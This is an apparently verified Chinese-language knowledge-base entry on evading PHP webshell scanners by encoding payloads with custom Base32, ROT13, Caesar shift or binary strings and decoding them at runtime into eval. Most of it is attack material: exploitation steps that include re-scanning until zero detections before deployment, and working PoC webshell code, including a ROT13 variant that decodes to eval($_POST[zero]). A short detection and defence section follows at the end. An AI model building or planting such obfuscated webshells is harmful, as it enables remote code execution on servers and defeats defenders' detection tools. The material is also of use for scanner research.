---
id: web-php-rce-webshell-custom-encoding-eval-scanner-bypass
title: PHP WebShell 免杀：自定义编码（Base32 换表/ROT13/二进制/ASCII 移位）+ eval 绕过编码函数查杀规则
type: scenario
domain: web
path: web/php/rce
technique: webshell-custom-encoding-eval-scanner-bypass
tags:
- php
- webshell
- evasion
- encoding
- base32
- rot13
- base64
- dshield
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V934
  verified_at: '2026-11-17T23:09:07+08:00'
  notes: 已对照原文全文与 15/15 图核对：base64 基线 HEUR.WebShell.Chopper.A.1(图01)、自定义 Base32 样本 webdir+ 0/1(图02)、凯撒样本 webdir+ 1/1 但 D盾 0(图03/04)、D盾 批量扫描多份编码样本 0 可疑(图05)，PoC 与原文代码一致。修正：原文未写 D盾 版本（删去虚构的 2.1.6.2，改为版本未标注）；原文仅 Base32 有 webdir+ 0/1 截图，二进制样本仅见 D盾 结果，已按证据改写效果表述。未指定受影响版本（非组件类）。
url: /docs/web/php/rce/web-php-rce-webshell-custom-encoding-eval-scanner-bypass/
draft: false
kb_aliases:
- 自定义编码 webshell
- Base32 免杀马
- 凯撒 webshell
- ROT13 webshell
- 二进制 payload webshell
- 编码函数查杀绕过
---

## 一句话结论

杀软/查杀工具常把 `base64_decode` 等编码函数和编码后的关键字加入规则，直接使用会被识别；把 PHP 代码用自定义 Base32 换表、ASCII 移位（凯撒）、ROT13 或二进制字符串编码后写入 webshell，运行时用自写解码函数还原再 `eval`，文件里既没有明文敏感词也没有被规则收录的编码函数特征，可绕过这类正则查杀（原文实测 Base32 样本过 webdir+ 0/1；凯撒样本仍被 webdir+ 检出 1/1 但 D盾 0 可疑；ROT13/二进制样本在 D盾 3 文件批量扫描中均 0 可疑，效果取决于对方的规则集）。

## 原理

- **检测模型是字面/函数名匹配**：扫描器把 `base64_decode`、`eval($_POST...)`、编码后的关键字等加入特征库；只要是常见编码方式，解码函数名本身就会成为特征。
- **自定义编码改变“特征形状”**：用自写函数实现 Base32（自定义 32 字符表）、ASCII 移位（每个字符 `+3`）、ROT13、二进制串转字节等，文件中只有无害的字母表、移位运算和循环，没有 `base64_decode` 之类被规则收录的名字；`eval` 参数来自运行时解码结果，静态看不到明文代码。
- **为什么能执行**：PHP 的 `eval` 接收运行时拼接出的字符串；解码函数是普通 PHP 代码，不依赖被禁的扩展。只要解码结果正确，行为与明文马一致。
- **效果边界**：原文样本中 Base64 直接马被检出 `HEUR.WebShell.Chopper.A.1`；自定义 Base32 样本 webdir+ 0/1 通过；凯撒样本仍被 webdir+ 检出，但 D盾 0 可疑；ROT13/二进制样本在 D盾 批量扫描中 0 可疑。说明不同扫描器的规则集不同，换编码只对“规则里没有该编码形态”的工具有效。

## 触发条件

- 目标为 PHP 5.x/7.x（`eval` 一直可用；若用 `assert` 执行字符串则需 `zend.assertions=1`）。
- webshell 文件可落地并可被 PHP 解析（上传、写入、文件包含）。
- 查杀工具以正则/关键字匹配为主，未对自定义解码做语义还原（原文测试所用 D盾 版本未标注，文章发布于 2021-03）。
- 攻击者能通过 POST/GET 提交待执行 PHP 代码。

## 利用步骤

1. 选择一种目标扫描器规则未覆盖的编码：自定义 Base32 字母表、ASCII 移位、ROT13、二进制串转 `pack` 等。
2. 在 webshell 中实现对应解码函数，把 `base64_decode(payload)` 形态替换为自写 `SYXJ()`/`HHGJ()`/`BinToStr()` 等。
3. 用类封装或注释包裹 `eval` 调用（如 `@eval("/*GnSpe=u*/".$decoded."/*GnSpe=u*/")`），减少 `eval($_POST)` 直连形态。
4. 将编码后的 payload 写入属性/变量，运行时解码再 eval。
5. 用目标扫描器复测（原文用 webdir+ 与 D盾），确认 0 检出后再投放；注意同一文件换扫描器可能仍被检出。

## PoC

Base32 自定义编码 + eval（原文样本精简，`mv3gc3bierpvat2tkrnxuzlsn5ossoy` 为编码后的 payload）：

```php
<?php
class KUYE{
    public $DAXW = null; public $LRXV = null;
    function __construct(){
        $this->DAXW = 'mv3gc3bierpvat2tkrnxuzlsn5ossoy';
        $this->LRXV = @SYXJ($this->DAXW);
        @eval("/*GnSpe=u*/".$this->LRXV."/*GnSpe=u*/");
    }}
new KUYE();
function SYXJ($QSFX){
    $NLHB=''; $v=0; $vbits=0;
    for($i=0,$j=strlen($QSFX); $i<$j; $i++){
        $v <<= 5;
        if($QSFX[$i] >= 'a' && $QSFX[$i] <= 'z'){ $v += (ord($QSFX[$i]) - 97); }
        elseif($QSFX[$i] >= '2' && $QSFX[$i] <= '7'){ $v += (24 + $QSFX[$i]); }
        else { exit(1); }
        $vbits += 5;
        while($vbits >= 8){ $vbits -= 8; $NLHB .= chr($v >> $vbits); $v &= ((1 << $vbits) - 1); }
    }
    return $NLHB;
}
```

ROT13 变体（`riny(...)` 解码后为 `eval(...)`）：

```php
<?php
class KUYE{
    public $DAXW = null; public $LRXV = null;
    function __construct(){
        $this->DAXW = 'riny($_CBFG[mreb]);';
        $this->LRXV = @str_rot13($this->DAXW);
        @eval("/*GnSpe=u*/".$this->LRXV."/*GnSpe=u*/");
    }}
new KUYE();
```

ASCII 移位变体把每个字符 `+3`（`bs^i%!\MLPQXwbolZ&8` → `eval($_POST[zero])` 类 payload）；二进制变体用 `base_convert`/`pack` 把 `0/1` 串还原为字节。原文未给出目标环境的 PHP 版本，样本在本地 PHP 环境验证连接执行。

## 变体与关联

- 变体：按位取反 `~` 构造函数名、XOR 编码函数名、多进制/自定义字典编码；本质都是“文件中不出现被规则收录的编码函数与明文关键字”。
- 关联：`[[web-php-rce-webshell-string-not-dynamic-call-av-bypass]]`（按位取反 + 可变变量 + array_map）、`[[web-php-rce-webshell-name-rebuild-callback-goto-multilayer]]`（函数名分片重建）、`[[web-php-rce-upload-chr-ascii-webshell-waf-bypass]]`（chr 拼接 ASCII 马）、`[[code-analysis-reverse-obfuscation-php-eval-gzinflate-echo-unwrap]]`（编码外壳的逆向还原）。
- 边界：编码只是静态特征规避，无法绕过会动态执行/沙盒求值的检测；原文的 Base32/ROT13/二进制对 D盾 有效，但凯撒仍被 webdir+ 检出，说明必须针对目标规则集选型。PHP 8 起 assert 字符串求值移除，需改用 eval。

## 检测与防御

- 检测：静态扫描除关键字外应识别自定义解码循环（字符表、移位、循环拼接）与“解码结果直接进 eval”的动态调用形态；沙盒实际执行并跟踪 eval 参数。
- 分析侧：遇到 `str_rot13`/自定义 Base32/二进制转换时，直接把解码函数改为 echo 或本地复跑，还原明文 payload。
- 防御：上传目录禁止 PHP 解析、Web 目录只读；`disable_functions` 禁用 eval/assert（PHP 8 已移除 assert 字符串求值）；部署 RASP 监控动态调用；不要只依赖单一扫描器结论。
